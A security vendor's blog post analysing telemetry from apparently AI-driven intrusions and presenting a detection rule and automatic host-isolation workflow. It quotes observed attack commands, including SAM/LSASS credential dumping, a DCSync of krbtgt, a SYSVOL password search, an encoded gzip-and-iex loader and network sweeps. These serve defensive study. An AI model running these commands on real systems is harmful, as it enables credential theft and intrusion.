---
title: "36 hours, no isolation: Automating containment for agentic attacks"
source: https://www.elastic.co/security-labs/threat-command/agentic-attack-endpoint-telemetry-detection
source_host: www.elastic.co
clip_date: 2026-12-12T02:17:22+08:00
trace_id: 7a869eb2-728a-4611-a227-2d693e932f29
content_hash: 50b0704ebb9369ceba1b974c6de0c37905495be5eff4e18ab4462d95c934a069
status: synced
tags: []
series: null
feed_source: Elastic Security Labs
ai_summary: null
ai_summary_style: null
images_status:
  total: 3
  succeeded: 3
  failed_urls: []
notion_page_id: 43375244-d011-8168-9c68-d8c2dd7d912c
ioc: null
---

Over 30 days, we analyzed more than 15,000 [Elastic Defend](https://www.elastic.co/security/xdr) behavior alerts from four suspected agentic attack sessions. Across eight hosts, the activity kept alerting for 36 hours and 54 minutes, and one Linux web server accounted for more than 19 of those hours by itself. Defend denied individual actions on several of the hosts. The sessions carried on anyway, which is what we expected after [reading the source of five of these frameworks](https://www.elastic.co/security-labs/threat-command/agentic-offensive-frameworks-detection-artex): they are built to route around a block rather than stop. Four things turn up again and again. Numbered task identifiers like i39350_secrets, Base64 payload staging, repeated shell and curl loops, and echo banners that label output for a parser. We built an [ES|QL](https://www.elastic.co/elasticsearch/piped-query-language) rule on two of them and wired it to a workflow that isolates the host in about three seconds. The cloud half of this story is in our [CloudTrail analysis of an AI-run AWS intrusion](https://www.elastic.co/security-labs/threat-command/cyberstrikeai-aws-cloudtrail-intrusion).

## Why do agentic attacks generate alerts faster than analysts can triage?

Human-operated attacks often involve pauses between steps. Automated frameworks can issue commands, consume output, and proceed rapidly. On one observed host, the busiest hour produced 33 alert documents per minute on average. Alert volume is not a direct measure of command execution rate, but it illustrates the volume defenders may need to process.

Existing behavior rules can detect many of the underlying techniques. The challenge is responding before further steps occur.

This article examines the recurring patterns in those sessions, how we built a detection around two of them, and how automated response can shorten time to containment.

## Recurring task identifiers and other execution patterns

Across the observed sessions, we identified recurring [task-like identifiers](https://github.com/BaaRai/ARTEX/blob/main/agent/worker.go#L391-L399) in files, directories, and scripts. Examples include i39350_secrets, i2113pl and i44184. The identifiers contain four to seven digits, sometimes followed by a suffix suggesting the task objective, such as secrets, lsa, smb, probe or enum. We refer to these as intent IDs, although their exact semantics are inferred from the telemetry.

These identifiers are more useful as correlation clues than as individual blocklist entries. Increasing numbers suggest task progression, repeated identifiers across hosts suggest related activity, and out-of-order numbers may indicate repeated or parallel tasks.

The IDs show up in predictable places:

**Where it appears**

**Example**

Scratch directories

`C:\Windows\Temp\i44184\`

Scheduled task names

`schtasks /create /tn i2113pl`

Script filenames

`i43345_sys.ps1`

PHP files dropped into web roots

`i1278probe.php`

`certutil -decode` targets

`i4952c.b64`

Over 30 days of telemetry, this single pattern tied together thousands of matching alerts across multiple hosts and environments, out of over 15,000 total behavior alerts those hosts produced.

Only a subset of alerts contained these identifiers. At the peak hour on one IIS host, 1,092 of 1,992 behavior alerts carried an ID. Six hours later, the observed command loop no longer carried the label. Repeated shell execution, payload decoding and structured output therefore provide important complementary context.

### Alert tempo across the four agentic attack sessions

The observed sessions showed alert bursts separated by quieter periods. This is consistent with task-oriented execution, although telemetry does not establish what the framework was doing between bursts.

We saw four distinct sessions over the 30-day window. The Windows credential-harvesting sessions generated relatively few alerts: `reg save` of SAM, SECURITY, and SYSTEM hives into a scratch directory, the same operation repeated on a second host eleven minutes later via WMI, then an LSASS dump two hours after that. The intent ID hours were the quietest hours on those hosts, with alerts related to the operation.

The web-server sessions generated much more activity. A Linux PHP server and a Windows IIS application each produced thousands of behavior alerts per day. The intent-ID steps were embedded inside much larger `curl`, `net use`, and PowerShell loops. On the busiest day, one IIS host generated 5,007 behavior alerts across the hours that matched.

The observed footholds included:

-   IIS application servers
    
-   PHP/WordPress sites
    
-   SQL Server instances running under service accounts
    
-   A database container with mounted credentials
    

Activity included internal reconnaissance, credential access, payload staging and attempts to reach identity infrastructure.

## What agentic attack command lines look like in endpoint telemetry

The following examples illustrate recurring execution patterns rather than provide an exhaustive list of techniques. Identifying details and secrets are redacted.

Structured reconnaissance. One Linux shell command used a series of echo banners, including ===SQL_CTX===, ===DATA_LS_Z===, ===LVSH_CTX===, ===WWW_CTX===, ===LOCAL_CTX=== and ===END===. Between these labels, ls and stat collected SELinux contexts, ownership and permissions for database backups, scripts and directories. The labels make it easier for a program to parse each section of the output.

The same echo-banner pattern appeared repeatedly in a Linux database container. Commands grouped environment, container, network, filesystem and credential-related discovery under labels such as ===ENVIRON===, ===CGROUP===, ===DOCKERSOCK=== and ===DONE===. Other commands inventoried available utilities. The labels varied between commands, but the approach remained similar. Output was often bounded or sorted, and errors were suppressed or captured. In one example, the collected output was encoded as a single Base64 string. This is consistent with a command runner collecting results for subsequent processing, although the telemetry does not reveal how those results were consumed.

Encoded script staging. Another Linux command used base64 -d to write a script under /var/tmp/i10770g1.sh, followed by shell execution of that file. We saw the same combination of encoded data, task identifiers, and shell execution elsewhere in the telemetry. Similar staging behavior appeared in Windows telemetry involving certutil. Base64 is an encoding, not encryption, and its use alone is not suspicious. The container examples also show Base64 being used in the opposite direction, to encode collected output rather than decode staged content. These are distinct uses of the same utility and should not be treated as equivalent detection signals.

The following excerpts come from the observed Linux and Windows environments.

Linux examples from the collected telemetry (selected excerpts):

**1\. SELinux and filesystem discovery. The shell uses labeled output sections to inspect file permissions, ownership, and SELinux security contexts.**

echo "===DATA_LS_Z===" ls -laZ /data echo "===SQL_CTX===" stat -c '%n|%C' /data/<redacted>.sql 2>&1

**2\. Container discovery. Labels used for container and mount inspection.**

echo ===CGROUP=== cat /proc/1/cgroup 2>/dev/null; echo ===DOCKERSOCK=== ls -la /var/run/docker.sock /run/docker.sock 2>&1

**3\. Network discovery. Labeled routing and neighbor information.**

echo ===ROUTE=== ip route echo ===NEIGH=== ip neigh

**4\. Tool inventory. Available utilities, identity, and OS information.**

echo "=== which ===" echo "=== id ===" echo "=== os ==="

**5\. Output encoding. Grouped reconnaissance output encoded as a single string.**

base64 -w 0

**6\. Script staging. Decoding to a task-named temporary script, followed by shell execution.**

base64 -d > /var/tmp/i10770g1.sh

Additional examples from Windows and Linux:

**7\. DCSync, encoded, on the SQL host. The parent is powershell -EncodedCommand. Decoded, it loads a copy of DSInternals from the intent directory, takes a network logon as the directory-sync account, impersonates that token, and replicates krbtgt.**

Import-Module 'C:\\Windows\\Temp\\i44184\\DSInternals\\DSInternals.psd1' -Force $ok = \[NetLogon\]::LogonUser('<sync-account>', '<domain>', '<redacted>', 9, 0, \[ref\]$tok) $ctx = (New-Object System.Security.Principal.WindowsIdentity($tok)).Impersonate() try { $r = Get-ADReplAccount -SamAccountName krbtgt -Domain <domain> -Server <domain> 'DCSYNC_OK ' + $r.SamAccountName } finally { $ctx.Undo() }

Logon type 9 is `LOGON32_LOGON_NEW_CREDENTIALS`: the token is used for the network call, which is what a replication request needs.

**8\. Virtual-host sweep with curl --resolve. One internal address, many names. The status line is the only thing kept.**

for %h in (www.target erp.target api.target intranet.target admin.target) do @curl.exe -sk -m 4 -o NUL -w "%h %{http_code} %{size_download}\\n" --resolve %h:443:10.x.x.x https://%h/

**9\. Address sweep, same trick. One name, the last octet walks a subnet. 108 alerts on a single parent like this.**

for %i in (2 12 14 33 34 50 51 98 99 245) do @curl.exe -sk -m 4 -o NUL -w "IP=%i %{http_code} %{size_download}\\n" --resolve stage.target:443:10.x.x.%i https://stage.target/

**10\. Port sweep in PowerShell, from the IIS host. The same loop is repeated per address. A second pass uses 88, 135, 389, 636, 3268, 3269.**

$o = @() foreach ($p in @(21, 22, 53, 80, 139, 443, 445, 3389, 5985, 8443)) { $c = New-Object Net.Sockets.TcpClient try { $t = $c.ConnectAsync('<ip>', $p) if ($t.Wait(900) -and $c.Connected) { $o += $p } } catch {} $c.Close() }

**11\. Three hives, one intent directory.**

reg save HKLM\\SAM C:\\Windows\\Temp\\i1863\\SAM.hiv /y reg save HKLM\\SECURITY C:\\Windows\\Temp\\i1863\\SECURITY.hiv /y reg save HKLM\\SYSTEM C:\\Windows\\Temp\\i1863\\SYSTEM.hiv /y

**12\. LSASS, two hours later, next ID.**

rundll32.exe C:\\Windows\\system32\\comsvcs.dll, MiniDump <pid> C:\\Windows\\Temp\\i2012\\lsass.dmp full

**13\. The task name is the ID. Run as SYSTEM, once, from WinRM on one host and from the WMI host on another (remote execution using the Administrator account).**

schtasks /create /tn i43345sys /tr "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\ProgramData\\i43345_sys.ps1" /sc ONCE /ru SYSTEM /f

**14\. Group Policy preferences on the domain. The IIS identity, after the hive export.**

pushd \\\\<dc>\\SYSVOL\\<domain> && findstr /s /i /m /c:cpassword /c:password /c:secret \*.xml \*.bat \*.ps1 \*.cmd

**15\. The next stage is not on the command line. The encoded launcher only reassembles it. Eight chunks, gzip, then iex. Sister files in the same hour are named i40730_rel.b64 and i40730_tkdc.b64.**

$b = '' 0..7 | ForEach-Object { $b += \[IO.File\]::ReadAllText("i39887_b_c$\_.txt") } $b = $b -replace '\[^A-Za-z0-9+/=\]', '' $g = New-Object IO.Compression.GzipStream( (New-Object IO.MemoryStream(, \[Convert\]::FromBase64String($b))), \[IO.Compression.CompressionMode\]::Decompress) iex (New-Object IO.StreamReader($g)).ReadToEnd()

**16\. The Linux host reads the site's own database configuration. php-fpm to php -r, pulling the DB\_\* defines out of wp-config.php and opens mysqli as that user. A sibling step writes the probe with echo <base64> | base64 -d > i1278probe.php.**

**17\. Email data collection and potential exfiltration.**

PHP-FPM spawned shells that decoded SQL into a hidden temporary file and invoked a PHP script to query WordPress email logs. Output was bounded by line length and count.

bash -c echo <redacted Base64 SQL> | base64 -d > /tmp/.sql php /tmp/.wq2.php 2>&1 | cut -c1-220 | head -46

A separate shell branch made an outbound TCP connection on port 3306. This suggests possible exfiltration, but the alert does not establish that email data was transferred.

**18\. SMB enumeration using curl.**

A SYSTEM shell in an Apache Tomcat working directory used curl to access an SMB IPC$ share with an Art3x-prefixed password. Authentication success and framework attribution are unconfirmed.

cmd /c C:\\Windows\\System32\\curl.exe \[arguments redacted\] smb://<internal-ip>/IPC$/ Observed credential prefix: Art3x

Legitimate automation can also produce structured output and self-contained commands.

## Which Elastic Defend rules fire most during an agentic attack

In the observed sessions, the top three rules (web-server child-process rules and a payload-decode rule) accounted for nearly 80% of behavior alerts. This concentration reflects repeated shell execution and payload decoding, rather than a broad distribution of unrelated techniques.

![Agentic attack telemetry: top Elastic Defend rules, ATT&CK tactics, and process distribution led by curl.exe](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f45b0def6120e2ad.png)

Lower-volume rules provided additional context about potential objectives. Credential-access rules produced just over a hundred alerts across several hosts, scheduled-task creation fewer than two hundred, and certutil decode 60. These signals can be easy to overlook amid thousands of web-server execution alerts.

The challenge is separating repeated execution from activity that indicates a more consequential objective. Web-server child processes can be legitimate, while credential-access alerts alone may not reveal the wider sequence. Correlating the signals provides a more useful view.

Several complementary patterns recur across sessions.

**Signal**

**What it looks like**

**Why it occurs**

Task identifiers

`i39350_secrets`, `i44184`

Task-oriented orchestration

High when correlated

Employee IDs, mkdtemp suffixes

Encoded payload staging

`base64 -d`, `certutil -decode`

Avoids long command lines

Medium

Legitimate deployment tooling

Repeated shell and curl loops

`for %i in (...) do curl`

Programmatic iteration

Medium

Monitoring, health checks

Echo section banners

`===CGROUP===`

Output labeled for a parser

High when combined

AI coding assistants

The Decoded Payload Piped to Interpreter rule fired 1,151 times on one Linux host. These patterns help characterize automated execution even when task identifiers are absent.

We use naming conventions and structured output to correlate behavior alerts. The implemented detection specifically matches task identifiers or echo banners and applies alert-volume or rule-diversity thresholds. The other patterns provide investigative context rather than independent triggers in this query.

Behavior alerts dominated the observed sessions. The chart below shows a ratio of roughly 50 to 1 compared with malicious-file, ransomware and shellcode-thread alerts combined. Much of the activity involved existing system utilities and scripts rather than files detected by signatures. File-focused detection alone may therefore miss substantial parts of these sessions.

![Elastic Defend alerts by event code: over 15,000 behavior alerts against negligible file and ransomware counts](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1c4b90e1cb9a1758.png)

## Building an ES|QL rule for agentic attack detection

The detection rule we built runs as ES|QL over `logs-endpoint.alerts-*`, scoped to behavior alerts. It evaluates each host in one-hour clock-aligned buckets and fires when either condition is met:

For intent-ID matches, the rule looks for the ID pattern across `process.command_line`, `process.parent.command_line`, `process.executable`, `process.parent.executable`, and `file.path`. The ID has three shapes:

-   A suffixed form like `i39350_secrets` preceded by a delimiter (so temp-file names like `apt-dpkg-install-i9939n` from `mkdtemp` don't match)
    
-   A framework-prefixed form like `artex-i42463` or `probe_i21481`
    
-   A bare directory under a scratch path like `Temp\i44184\` or `/tmp/i21481/`
    

Profile directories (`Users\i802668`) are excluded by anchoring the scratch-dir arm to known parent directories.

For commands containing three or more structured echo section labels, the query requires at least one matching banner event and three distinct behavior rules across the filtered host-hour group. Legitimate AI coding assistants and other automation can produce similar output, so banner structure alone is insufficient.

The thresholds differ by signal.

**Intent-ID arm**

**Banner arm**

**Alert count**

10 or more

1 or more

**Rule diversity**

2 or more distinct rules

3 or more distinct rules across the filtered group, which may include ID matches

**Condition**

Either threshold alone fires

Both must be met

**What it catches**

Task identifiers in command lines, executables and file paths

Commands with three or more structured echo section labels

**Why the threshold differs**

The identifier is specific enough that volume or rule spread alone is sufficient

Legitimate AI coding assistants and other automation produce similar output, so banner structure alone is insufficient

The query also computes banner-specific rule diversity but does not use it in the final condition. Clock-aligned buckets can split related activity across hour boundaries.

False-positive tuning required several iterations. Corporate employee IDs used as Windows usernames, random temp-file suffixes from package managers, and benign AI coding assistants running discovery commands all matched early versions of the arms. We tuned each branch separately by restricting parent directories, tightening delimiter requirements, or raising the rule-diversity threshold.

The full ES|QL query:

## How long did the activity continue?

To understand the potential value of automated containment, we measured how long behavior alerts continued across eight Elastic Defend agents associated with the observed sessions.

We grouped alerts into visits, with a new visit starting whenever the gap between consecutive alerts exceeded 30 minutes. We measured each visit from its first to its last alert and added the durations together. Quiet periods between visits were not counted. This measures cumulative alerting time, not the total duration of a compromise.

Host role

Cumulative alerting time

Visits

Recorded prevention

Linux web server

19h 32m

10

No behavior denies

Windows web server

11h 35m

7

Individual actions denied

Web application server

3h 48m

5

No behavior denies

Windows host

54m

2

No behavior denies

Database server

44m

2

Individual actions denied

Windows host

18m

2

Individual actions denied

Windows host

2m

1

No behavior denies

Windows host

1m

1

Individual actions denied

Across the eight agents, the mean cumulative alerting time was 4 hours and 37 minutes, with a median of 49 minutes. Together, 30 visits accounted for 36 hours and 54 minutes of alerting activity. The two longest-running hosts accounted for approximately 84% of that time.

No host isolation was recorded in the alert records we examined. On four of the eight agents, we also observed no denied behavior alerts.

On one Windows web server, activity continued across multiple visits totaling over 11 hours despite more than 5,000 denied behavior alerts. On the Linux web server, behavior alerts accumulated over more than 19 hours across multiple visits without recorded prevention.

Blocking individual operations did not stop the wider activity on these hosts. Host isolation provides an additional response option by restricting network communication.

These measurements do not establish uninterrupted attacker activity or prove that isolation did not occur outside the available telemetry. Earlier containment could have reduced subsequent network-dependent activity.

The 36 hours of cumulative alerting motivated us to build a response workflow that correlates behavior alerts matching agentic offensive patterns and initiates host isolation when the detection criteria are met.

## Automating host isolation with Elastic Workflows

We built an Elastic Security response workflow that runs the detection logic every five minutes against the previous hour of behavior alerts. It resolves the agent, checks for an existing case, initiates isolation where applicable, and records the matching details.

The workflow follows a decision tree at each run:

1.  **Run the ES|QL query** against the last hour of behavior alerts. If no host-hour meets the threshold, stop.
    
2.  **Resolve the host.** Look up the Elastic agent ID for each matching host. If the agent is unknown (a host with no Defend enrollment), log the gap and skip isolation.
    
3.  **Check for an existing case.** Search for an open case tagged `agentic-attack` that already covers this host. If one exists, append the new alert details and skip to step 5.
    
4.  **Isolate the host.** Issue the network isolation command through the Elastic agent. The host keeps its agent connection but drops all other network traffic. This is the step that severs the harness's ability to reach the next target.
    
5.  **Open or update the case.** Create a case with the matched command lines, rule names, alert count, and time window, or add a new comment to the existing one. Tag it `agentic-attack` and `agentic-intent` for filtering.
    
6.  **Log the action.** Record the isolation, the agent ID, and the timestamp so the analyst who picks up the case knows what was done and when.
    

The demonstrated workflow completed in about three seconds. The five-minute schedule adds up to approximately five minutes of scheduling delay after qualifying alerts become searchable, assuming the next run matches them. Ingestion, threshold accumulation, execution and agent response can add further delay.

In a retrospective December example, the detection matched at 02:50 UTC on four alerts, including two certutil decode events associated with PHP files. Subsequent activity included internal reconnaissance and a burst of DNS queries, with 1,196 behavior alerts by 05:00 UTC. Earlier isolation might have disrupted network-dependent follow-on activity. This is a retrospective estimate, not an observed prevention outcome.

The screenshot below shows this workflow firing on a live match. The case description contains the command lines from the matched alerts (reg save HKLM\\SECURITY and reg export HKLM\\SECURITY\\Policy\\Secrets). The workflow's right panel shows each step completing: `set_host`, `when_agent_known`, `find_open_case`, `decide_respond`, `isolate_host`, `open_case`. The RDP "Reconnecting" dialog in the foreground is the isolation taking effect in real time: the host's network connection was severed by the agent.

![Elastic Workflows isolating a host on agentic attack alerts, with the RDP session dropping as isolation lands](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/92fd20180aa4c711.png)

Correlating multiple behavior alerts can provide a useful containment trigger before an analyst has reviewed every individual alert. Isolation can disrupt network-dependent activity, but it does not necessarily stop local execution or reverse actions already completed.

## What agentic attacks change for detection engineers

Agentic frameworks can orchestrate existing techniques in rapid succession. The observed sessions illustrate why defenders should consider execution patterns alongside individual technique detections.

Look for combinations of execution patterns rather than a single identifier. Task naming, encoded payload staging, repeated shell and curl execution, and structured echo output can help characterize a session. None is universal or uniquely agentic.

Grouping related behavior alerts by host and time window helps reveal patterns that individual alerts may not show. The thresholds used here are starting points for tuning against local telemetry.

Consider automated responses where detection confidence and operational policy justify it. Host isolation can disrupt network-dependent activity and provide an analyst with a contained host to investigate. Production-server criticality, false positives, agent availability and recovery procedures should inform the decision. An existing open case is not itself proof that a host remains isolated.

Existing LLM-based higher-order detection rules offer another way to correlate and triage related alerts. [LLM-Based Attack Chain Triage by Host](https://github.com/elastic/detection-rules/blob/2356c77bef3c8514d0f0990d1127fd63adb5622a/rules/cross-platform/multiple_alerts_llm_attack_chain_triage_by_host.toml#L24) evaluates alerts from the same host for signs of a coherent attack chain, including command lines, file activity, DNS and registry changes. [LLM-Based Compromised User Triage by User](https://github.com/elastic/detection-rules/blob/2356c77bef3c8514d0f0990d1127fd63adb5622a/rules/cross-platform/multiple_alerts_llm_compromised_user_triage.toml#L23) examines alerts tied to a user across hosts and data sources for indications of account compromise. Both return a verdict, confidence score, and short summary for analyst review. They can help prioritize related malicious activity, including activity discussed here.

The detection rule is available in the Elastic detection rules repository, [Multiple Elastic Defend Alerts from an Agentic Attack](https://github.com/elastic/detection-rules/blob/2356c77bef3c8514d0f0990d1127fd63adb5622a/rules/cross-platform/execution_multiple_endpoint_alerts_agentic_intent_id.toml#L11) and the response workflow [Isolate Host on Agentic Attack Alerts](https://github.com/elastic/workflows/blob/main/library/workflows/isolate-agentic-attack-host/isolate-agentic-attack-host.yaml) is in the [Elastic workflows](https://github.com/elastic/workflows) repository.
